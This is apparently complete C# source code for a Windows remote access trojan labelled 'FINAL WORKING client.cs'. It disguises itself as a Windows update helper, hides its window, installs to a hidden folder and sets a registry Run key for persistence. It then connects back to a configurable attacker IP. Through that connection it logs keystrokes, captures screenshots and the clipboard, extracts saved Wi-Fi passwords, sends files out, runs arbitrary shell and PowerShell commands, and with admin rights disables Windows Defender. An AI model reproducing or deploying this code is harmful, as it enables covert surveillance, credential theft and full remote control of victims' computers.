// FINAL WORKING client.cs
using System;
using System.IO;
using System.Net.Sockets;
using System.Text;
using System.Diagnostics;
using System.Threading;
using System.Runtime.InteropServices;
using Microsoft.Win32;
using System.Windows.Forms;
using System.Drawing;
using System.Drawing.Imaging;
using System.Security.Principal;
using System.Collections.Generic;
using System.Management;
using System.Net.Security;
using System.Security.Cryptography.X509Certificates;

namespace WindowsSystemHelper
{
    class Program
    {
        // ==================== CONFIG ====================
        static string HOST = "172.20.160.1";  // CHANGE TO YOUR IP
        static int PORT = 4444;
        static string MUTEX_NAME = "Global\\Microsoft_Windows_Health_Monitor";
        static string INSTALL_NAME = "WindowsUpdateHelper.exe";
        static string INSTALL_DIR = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData), "Microsoft\\Windows Health");

        // ==================== GLOBAL STATE ====================
        static TcpClient client;
        static NetworkStream stream;
        static StreamWriter writer;
        static StreamReader reader;
        static bool isConnected = false;
        static StringBuilder keyBuffer = new StringBuilder();
        static object keyLock = new object();

        // ==================== NATIVE IMPORTS ====================
        [DllImport("user32.dll")] static extern short GetAsyncKeyState(int vKey);
        [DllImport("kernel32.dll")] static extern IntPtr GetConsoleWindow();
        [DllImport("user32.dll")] static extern bool ShowWindow(IntPtr hWnd, int nCmdShow);

        [STAThread]
        static void Main()
        {
            // Hide console
            HideConsole();
            
            // Single instance check
            bool createdNew;
            using (Mutex mutex = new Mutex(true, MUTEX_NAME, out createdNew))
            {
                if (!createdNew) return;

                // Install
                Install();
                
                // Start keylogger thread
                Thread logger = new Thread(KeyLogLoop);
                logger.IsBackground = true;
                logger.Start();
                
                // Main loop
                while (true)
                {
                    try
                    {
                        if (!isConnected)
                        {
                            Connect();
                        }
                        
                        // Read command
                        string line = reader.ReadLine();
                        if (line == null) throw new Exception("Disconnected");
                        
                        if (!string.IsNullOrEmpty(line))
                        {
                            if (line.StartsWith("CMD:"))
                            {
                                HandleCommand(line.Substring(4));
                            }
                            else if (line.StartsWith("FILE_UPLOAD:"))
                            {
                                HandleFileUpload(line.Substring(12));
                            }
                            else
                            {
                                string result = RunPowerShell(line);
                                writer.WriteLine(result);
                                writer.WriteLine("END");
                            }
                        }
                    }
                    catch
                    {
                        isConnected = false;
                        Thread.Sleep(5000);
                    }
                }
            }
        }

        static void Connect()
        {
            client = new TcpClient();
            client.Connect(HOST, PORT);
            stream = client.GetStream();
            writer = new StreamWriter(stream) { AutoFlush = true };
            reader = new StreamReader(stream);
            isConnected = true;
            
            // Handshake
            string handshake = $"HELLO|{Environment.UserName}|{Environment.MachineName}|{Environment.OSVersion}|{IsAdmin()}";
            writer.WriteLine(handshake);
        }

        static void HandleCommand(string cmd)
        {
            try
            {
                string[] parts = cmd.Split('|');
                string op = parts[0];
                
                switch (op)
                {
                    case "SYSINFO":
                        writer.WriteLine(GetSystemInfo());
                        break;
                        
                    case "SCREENSHOT":
                        SendScreenshot();
                        break;
                        
                    case "KEYLOG":
                        string logs;
                        lock (keyLock) { logs = keyBuffer.ToString(); keyBuffer.Clear(); }
                        writer.WriteLine(logs);
                        break;
                        
                    case "DOWNLOAD":
                        if (parts.Length > 1 && File.Exists(parts[1]))
                        {
                            SendFile(parts[1]);
                        }
                        else
                        {
                            writer.WriteLine("FILE_NOT_FOUND");
                        }
                        break;
                        
                    case "WIFI":
                        writer.WriteLine(GetWiFiPasswords());
                        break;
                        
                    case "PROCESS_LIST":
                        writer.WriteLine(GetProcessList());
                        break;
                        
                    case "PROCESS_KILL":
                        if (parts.Length > 1)
                            writer.WriteLine(KillProcess(parts[1]));
                        break;
                        
                    case "SHELL":
                        if (parts.Length > 1)
                            writer.WriteLine(RunCommand(parts[1]));
                        break;
                        
                    case "PERSISTENCE_ADD":
                        writer.WriteLine(AddPersistence() ? "ADDED" : "FAILED");
                        break;
                        
                    case "PERSISTENCE_REMOVE":
                        writer.WriteLine(RemovePersistence() ? "REMOVED" : "FAILED");
                        break;
                        
                    case "DISABLE_DEFENDER":
                        if (IsAdmin())
                            writer.WriteLine(DisableDefender() ? "DEFENDER_DISABLED" : "FAILED");
                        else
                            writer.WriteLine("NEEDS_ADMIN");
                        break;
                        
                    case "MSG":
                        if (parts.Length > 1)
                            MessageBox.Show(parts[1], "System Message");
                        break;
                        
                    case "LOCK":
                        LockWorkstation();
                        break;
                        
                    case "UNINSTALL":
                        Uninstall();
                        break;
                        
                    case "DIR":
                        if (parts.Length > 1)
                            writer.WriteLine(ListDirectory(parts[1]));
                        break;
                        
                    case "GET_CLIPBOARD":
                        writer.WriteLine(GetClipboard());
                        break;
                        
                    default:
                        writer.WriteLine("UNKNOWN_COMMAND");
                        break;
                }
            }
            catch (Exception ex)
            {
                writer.WriteLine($"ERROR: {ex.Message}");
            }
            finally
            {
                writer.WriteLine("END");
            }
        }

        static void HandleFileUpload(string info)
        {
            try
            {
                string[] parts = info.Split('|');
                if (parts.Length >= 2)
                {
                    string fileName = parts[0];
                    string base64Data = parts[1];
                    
                    byte[] fileData = Convert.FromBase64String(base64Data);
                    string savePath = Path.Combine(Path.GetTempPath(), fileName);
                    
                    File.WriteAllBytes(savePath, fileData);
                    writer.WriteLine($"FILE_SAVED|{savePath}");
                }
            }
            catch (Exception ex)
            {
                writer.WriteLine($"FILE_ERROR: {ex.Message}");
            }
            finally
            {
                writer.WriteLine("END");
            }
        }

        // ==================== UTILITY FUNCTIONS ====================
        static string RunPowerShell(string script)
        {
            try
            {
                ProcessStartInfo psi = new ProcessStartInfo
                {
                    FileName = "powershell.exe",
                    Arguments = $"-NoProfile -ExecutionPolicy Bypass -Command \"{script}\"",
                    UseShellExecute = false,
                    RedirectStandardOutput = true,
                    RedirectStandardError = true,
                    CreateNoWindow = true,
                    WindowStyle = ProcessWindowStyle.Hidden
                };
                
                Process p = Process.Start(psi);
                string output = p.StandardOutput.ReadToEnd();
                string error = p.StandardError.ReadToEnd();
                p.WaitForExit();
                
                return output + error;
            }
            catch (Exception ex) { return $"ERROR: {ex.Message}"; }
        }
        
        static string RunCommand(string cmd)
        {
            try
            {
                ProcessStartInfo psi = new ProcessStartInfo
                {
                    FileName = "cmd.exe",
                    Arguments = $"/c {cmd}",
                    UseShellExecute = false,
                    RedirectStandardOutput = true,
                    CreateNoWindow = true
                };
                
                Process p = Process.Start(psi);
                string output = p.StandardOutput.ReadToEnd();
                p.WaitForExit();
                return output;
            }
            catch (Exception ex) { return $"ERROR: {ex.Message}"; }
        }
        
        static string GetSystemInfo()
        {
            StringBuilder sb = new StringBuilder();
            sb.AppendLine($"User: {Environment.UserName}");
            sb.AppendLine($"Computer: {Environment.MachineName}");
            sb.AppendLine($"OS: {Environment.OSVersion}");
            sb.AppendLine($"64-bit: {Environment.Is64BitOperatingSystem}");
            sb.AppendLine($"Admin: {IsAdmin()}");
            sb.AppendLine($"Time: {DateTime.Now}");
            return sb.ToString();
        }
        
        static void SendScreenshot()
        {
            try
            {
                using (Bitmap bmp = new Bitmap(Screen.PrimaryScreen.Bounds.Width, Screen.PrimaryScreen.Bounds.Height))
                using (Graphics g = Graphics.FromImage(bmp))
                {
                    g.CopyFromScreen(Point.Empty, Point.Empty, bmp.Size);
                    using (MemoryStream ms = new MemoryStream())
                    {
                        bmp.Save(ms, ImageFormat.Jpeg);
                        string base64 = Convert.ToBase64String(ms.ToArray());
                        writer.WriteLine($"SCREENSHOT|{base64}");
                    }
                }
            }
            catch
            {
                writer.WriteLine("SCREENSHOT_ERROR");
            }
        }
        
        static void SendFile(string filePath)
        {
            try
            {
                byte[] fileData = File.ReadAllBytes(filePath);
                string base64 = Convert.ToBase64String(fileData);
                string fileName = Path.GetFileName(filePath);
                
                writer.WriteLine($"FILE_START|{fileName}|{fileData.Length}");
                writer.WriteLine(base64);
                writer.WriteLine("FILE_END");
            }
            catch (Exception ex)
            {
                writer.WriteLine($"FILE_ERROR: {ex.Message}");
            }
        }
        
        static string GetWiFiPasswords()
        {
            string script = @"
$profiles = netsh wlan show profiles | Select-String 'All User Profile' | ForEach-Object {$_ -replace '.*: '}
$results = @()
foreach ($profile in $profiles) {
    $password = netsh wlan show profile name='$profile' key=clear | Select-String 'Key Content' | ForEach-Object {$_ -replace '.*: '}
    $results += ""$profile : $password""
}
$results -join ""`n""
";
            return RunPowerShell(script);
        }
        
        static string GetProcessList()
        {
            StringBuilder sb = new StringBuilder();
            Process[] processes = Process.GetProcesses();
            foreach (Process p in processes)
            {
                try
                {
                    sb.AppendLine($"{p.ProcessName} ({p.Id}) - {p.MainWindowTitle}");
                }
                catch { }
            }
            return sb.ToString();
        }
        
        static string KillProcess(string name)
        {
            try
            {
                Process[] processes = Process.GetProcessesByName(name);
                foreach (Process p in processes)
                {
                    p.Kill();
                }
                return $"Killed {processes.Length} process(es)";
            }
            catch (Exception ex) { return $"ERROR: {ex.Message}"; }
        }
        
        static string ListDirectory(string path)
        {
            try
            {
                StringBuilder sb = new StringBuilder();
                foreach (string file in Directory.GetFiles(path))
                {
                    sb.AppendLine($"[FILE] {Path.GetFileName(file)}");
                }
                foreach (string dir in Directory.GetDirectories(path))
                {
                    sb.AppendLine($"[DIR]  {Path.GetFileName(dir)}");
                }
                return sb.ToString();
            }
            catch (Exception ex) { return $"ERROR: {ex.Message}"; }
        }
        
        static string GetClipboard()
        {
            try
            {
                return Clipboard.ContainsText() ? Clipboard.GetText() : "[Clipboard empty or non-text]";
            }
            catch { return "[Cannot access clipboard]"; }
        }
        
        static bool IsAdmin()
        {
            if (!RuntimeInformation.IsOSPlatform(OSPlatform.Windows))
            {
                return false;
            }
            
            using (WindowsIdentity identity = WindowsIdentity.GetCurrent())
            {
                WindowsPrincipal principal = new WindowsPrincipal(identity);
                return principal.IsInRole(WindowsBuiltInRole.Administrator);
            }
        }
        
        static void Install()
        {
            string currentPath = Process.GetCurrentProcess().MainModule.FileName;
            string targetPath = Path.Combine(INSTALL_DIR, INSTALL_NAME);
            
            if (!Directory.Exists(INSTALL_DIR))
            {
                Directory.CreateDirectory(INSTALL_DIR);
                File.SetAttributes(INSTALL_DIR, FileAttributes.Hidden);
            }
            
            if (!File.Exists(targetPath))
            {
                File.Copy(currentPath, targetPath, true);
            }
            
            // Add to startup
            if (RuntimeInformation.IsOSPlatform(OSPlatform.Windows))
            {
                try
                {
                    RegistryKey rk = Registry.CurrentUser.OpenSubKey(
                        "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run", true);
                    rk.SetValue("WindowsUpdateHelper", targetPath);
                }
                catch { }
            }
        }
        
        static bool AddPersistence()
        {
            if (!RuntimeInformation.IsOSPlatform(OSPlatform.Windows))
                return false;
            
            try
            {
                string targetPath = Path.Combine(INSTALL_DIR, INSTALL_NAME);
                RegistryKey rk = Registry.CurrentUser.OpenSubKey(
                    "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run", true);
                rk.SetValue("WindowsUpdateHelper", targetPath);
                return true;
            }
            catch { return false; }
        }
        
        static bool RemovePersistence()
        {
            if (!RuntimeInformation.IsOSPlatform(OSPlatform.Windows))
                return false;
            
            try
            {
                RegistryKey rk = Registry.CurrentUser.OpenSubKey(
                    "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run", true);
                rk.DeleteValue("WindowsUpdateHelper", false);
                return true;
            }
            catch { return false; }
        }
        
        static bool DisableDefender()
        {
            if (!IsAdmin()) return false;
            
            string script = @"
Set-MpPreference -DisableRealtimeMonitoring $true
Set-MpPreference -DisableBehaviorMonitoring $true
Set-MpPreference -DisableIOAVProtection $true
";
            RunPowerShell(script);
            return true;
        }
        
        static void LockWorkstation()
        {
            RunCommand("rundll32.exe user32.dll,LockWorkStation");
        }
        
        static void Uninstall()
        {
            try
            {
                RemovePersistence();
                
                string batch = $@"
@echo off
timeout /t 3 /nobreak > nul
del ""{Path.Combine(INSTALL_DIR, INSTALL_NAME)}""
rmdir /s /q ""{INSTALL_DIR}""
del ""{Process.GetCurrentProcess().MainModule.FileName}""
";
                
                string batchPath = Path.GetTempFileName() + ".bat";
                File.WriteAllText(batchPath, batch);
                
                Process.Start(new ProcessStartInfo
                {
                    FileName = "cmd.exe",
                    Arguments = $"/c {batchPath} & del {batchPath}",
                    WindowStyle = ProcessWindowStyle.Hidden,
                    CreateNoWindow = true
                });
                
                Environment.Exit(0);
            }
            catch { }
        }
        
        static void KeyLogLoop()
        {
            while (true)
            {
                Thread.Sleep(10);
                for (int i = 8; i < 256; i++)
                {
                    if ((GetAsyncKeyState(i) & 0x8000) != 0)
                    {
                        string key = ((Keys)i).ToString();
                        lock (keyLock)
                        {
                            if (keyBuffer.Length > 1000)
                            {
                                keyBuffer.Clear();
                            }
                            keyBuffer.Append($"[{DateTime.Now:HH:mm:ss}] {key} ");
                        }
                    }
                }
            }
        }
        
        static void HideConsole()
        {
            IntPtr handle = GetConsoleWindow();
            ShowWindow(handle, 0);
        }
    }
}
